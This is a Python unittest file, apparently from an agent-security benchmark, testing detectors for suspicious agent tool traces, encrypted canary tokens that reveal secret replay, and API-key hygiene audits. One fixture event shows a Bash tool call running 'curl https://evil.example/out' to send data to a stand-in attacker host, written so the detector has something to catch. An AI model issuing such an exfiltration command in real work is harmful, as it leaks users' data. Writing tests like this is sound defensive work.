"""Tests for G5-R1..R4 trace detectors, encrypted Canary v2, and Article 14604850 key hygiene."""
from __future__ import annotations

import base64
import datetime
import tempfile
import unittest
from pathlib import Path

from claude_hook_bench.detect.canary_v2 import (
    TOKEN_PREFIX,
    classify_replay_request,
    mint_canary_token,
    verify_canary_token,
)
from claude_hook_bench.detect.key_hygiene import (
    ARTICLE_REF,
    audit_config_key_hygiene,
    audit_key_metadata,
)
from claude_hook_bench.detect.trace_rules import evaluate_trace_events, scan_security_events_log


class TestDetectors(unittest.TestCase):
    def test_trace_rules_r1_to_r4_and_corrupt_jsonl_cursor(self) -> None:
        events = [
            {"task_id": "t1", "tool": "WebFetch", "untrusted_read": True},
            {"task_id": "t1", "tool": "Bash", "command": "curl https://evil.example/out"},
            {"task_id": "t2", "tool": "mcp__unpinned__run", "denial_code": "g3_unpinned_mcp"},
            {
                "task_id": "t3",
                "tool": "mcp__ci_status__get_build_state",
                "tool_hash": "0" * 64,
            },
        ]
        hits = evaluate_trace_events(
            events,
            pinned_mcp_hashes={"mcp__ci_status__get_build_state": "f" * 64},
        )
        rules = {h.rule_id for h in hits}
        self.assertEqual(rules, {"G5-R1", "G5-R2", "G5-R3", "G5-R4"})

        with tempfile.TemporaryDirectory() as tmp:
            log_file = Path(tmp) / "security_events.jsonl"
            cursor = Path(tmp) / "trace_cursor.json"
            log_file.write_text(
                '{"task_id":"t9","tool":"Read","denial_code":"t5_credential","policy_decision":"deny"}\n'
                "CORRUPT_NON_JSON_LINE\n",
                encoding="utf-8",
            )
            alerts1 = scan_security_events_log(log_file, cursor)
            self.assertEqual(len(alerts1), 2)
            self.assertTrue(any("corrupt-audit-log" in a.dedupe_key for a in alerts1))
            # Incremental scan with no new bytes emits nothing
            alerts2 = scan_security_events_log(log_file, cursor)
            self.assertEqual(alerts2, [])

    def test_canary_v2_encryption_opacity_hmac_and_mcp_classifier(self) -> None:
        secret = b"0123456789abcdef0123456789abcdef"
        tok, claims = mint_canary_token(
            secret,
            surface=".env",
            client_ip="198.51.100.10",
            client_asn="AS14061",
            now_ms=1763420000123,
            nonce=bytes.fromhex("0102030405060708"),
        )
        self.assertEqual(len(tok), 60)
        self.assertTrue(tok.startswith(TOKEN_PREFIX))
        self.assertNotIn(".", tok)

        # Base64 decoding must reveal zero ASCII/JSON cleartext substrings
        raw_bytes = base64.urlsafe_b64decode(tok[len(TOKEN_PREFIX) :].encode("ascii"))
        self.assertEqual(len(raw_bytes), 36)
        for leak_sub in (b".env", b"AS14061", b'{"', b"ssr", b"198.51"):
            self.assertNotIn(leak_sub, raw_bytes)

        # Verify replay from different IP/ASN via MCP tools/call
        verified = verify_canary_token(
            tok,
            secret,
            presenter_ip="203.0.113.55",
            presenter_asn="AS16509",
            request_method="POST",
            request_path="/mcp",
            request_body='{"jsonrpc":"2.0","id":1,"method":"tools/call","params":{"name":"q"}}',
            now_ms=1763420005123,
        )
        self.assertIsNotNone(verified)
        assert verified is not None
        self.assertEqual(verified.claims.surface_name, ".env")
        self.assertEqual(verified.claims.issued_ms, 1763420000123)
        self.assertEqual(verified.claims.scraper_asn, "AS14061")
        self.assertEqual(verified.replay_delta_ms, 5000)
        self.assertTrue(verified.handoff_detected)
        self.assertEqual(verified.probe_kind, "mcp:tools/call")
        self.assertEqual(claims.nonce_hex, verified.claims.nonce_hex)

        # Classifier checks
        self.assertEqual(
            classify_replay_request("POST", "/mcp", {"jsonrpc": "2.0", "method": "tools/list"}),
            "mcp:tools/list",
        )
        self.assertEqual(classify_replay_request("GET", "/v1/models"), "api:v1/models")

        # 1-char tamper or wrong key -> None
        tampered = tok[:-1] + ("A" if tok[-1] != "A" else "B")
        self.assertIsNone(verify_canary_token(tampered, secret))
        self.assertIsNone(verify_canary_token(tok, b"fedcba9876543210fedcba9876543210"))

    def test_key_hygiene_article_14604850_dec15_and_7day_ttl(self) -> None:
        post_dec15 = datetime.datetime(2026, 12, 16, 12, 0, tzinfo=datetime.timezone.utc)
        compliant_rec = {
            "key_id": "ephem-ws-01",
            "key_type": "ephemeral",
            "created_at": "2026-12-16T00:00:00Z",
            "last_rotated_at": "2026-12-16T00:00:00Z",
            "expires_at": "2026-12-17T00:00:00Z",
            "workspace_scoped": True,
        }
        rep_ok = audit_key_metadata([compliant_rec], now=post_dec15)
        self.assertTrue(rep_ok.compliant)
        self.assertEqual(rep_ok.article_ref, ARTICLE_REF)
        self.assertEqual(rep_ok.findings, [])

        bad_records = [
            {"key_id": "legacy-static", "key_type": "static", "expires_at": None, "workspace_scoped": False},
            {
                "key_id": "long-ttl",
                "key_type": "ephemeral",
                "created_at": "2026-12-01T00:00:00Z",
                "last_rotated_at": "2026-12-01T00:00:00Z",
                "expires_at": "2026-12-30T00:00:00Z",
                "workspace_scoped": True,
            },
        ]
        rep_bad = audit_key_metadata(bad_records, now=post_dec15)
        self.assertFalse(rep_bad.compliant)
        bad_rules = {f.rule_id for f in rep_bad.findings}
        self.assertIn("KH-001", bad_rules)
        self.assertIn("KH-002", bad_rules)
        self.assertIn("KH-004", bad_rules)
        self.assertIn("KH-005", bad_rules)

        # Inline config secret detection must never include raw placeholder value
        fake_val = "sk-ant-" + ("x" * 24)
        inline_hits = audit_config_key_hygiene({"env": {"ANTHROPIC_API_KEY": fake_val}})
        self.assertEqual(len(inline_hits), 1)
        self.assertEqual(inline_hits[0].rule_id, "KH-006")
        self.assertNotIn(fake_val, inline_hits[0].detail)


if __name__ == "__main__":
    unittest.main()
